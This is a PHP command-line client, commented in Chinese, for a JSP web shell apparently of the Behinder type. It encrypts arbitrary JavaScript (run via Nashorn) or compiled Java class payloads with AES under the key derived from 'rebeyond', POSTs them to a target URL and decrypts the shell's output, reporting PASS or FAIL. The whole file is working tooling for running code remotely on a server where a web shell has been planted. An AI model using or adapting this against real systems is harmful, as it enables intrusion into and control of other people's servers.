<?php
// JSP 壳客户端（A: Nashorn JS / B: defineClass class 字节）
// 用法:
//   php kaba2_jsp.php js  <url> "<JS代码>"     （或 @文件路径）
//   php kaba2_jsp.php cls <url> <payload.class>
// 响应差异：js 模式壳返回 base64(AES(输出))；cls 模式 payload 直接写 response（明文）
$mode = $argv[1] ?? "";
$url  = $argv[2] ?? "";
$arg  = $argv[3] ?? "";
if (!$mode || !$url) { fwrite(STDERR, "用法: php kaba2_jsp.php js|cls <url> <arg>\n"); exit(1); }

$key = substr(md5("rebeyond"), 0, 16);
$iv  = str_repeat(chr(0), 16);

if ($mode === "js") {
    $plain = (substr($arg, 0, 1) === '@') ? file_get_contents(substr($arg, 1)) : $arg;
} elseif ($mode === "cls") {
    if (!is_file($arg)) { fwrite(STDERR, "class 文件不存在: $arg\n"); exit(1); }
    $plain = file_get_contents($arg);
} else {
    fwrite(STDERR, "未知模式: $mode\n"); exit(1);
}

$enc = base64_encode(openssl_encrypt($plain, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $iv));

$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => "Content-Type: text/plain\r\n",
    "content" => $enc,
    "timeout" => 30,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
if ($resp === false || trim((string)$resp) === "") {
    fwrite(STDERR, "[FAIL] 空响应（壳未部署/超时/被拦截）\n"); exit(2);
}

if ($mode === "js") {
    $raw = base64_decode(trim($resp), true);
    if ($raw === false || strlen($raw) % 16 !== 0) {
        fwrite(STDERR, "[FAIL] 响应非 base64/非 16 倍数（len=" . strlen((string)$resp) . "）: " . substr($resp, 0, 80) . "\n");
        exit(3);
    }
    $out = openssl_decrypt($raw, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $iv);
    echo "DEC=" . var_export($out, true) . "\n";
    echo (is_string($out) && strlen($out) > 0 ? "[PASS] 解密成功\n" : "[FAIL] 解密为空\n");
} else {
    echo "RAW=" . trim($resp) . "\n";
    echo (strlen(trim($resp)) > 0 ? "[PASS] 有响应\n" : "[FAIL] 空响应\n");
}
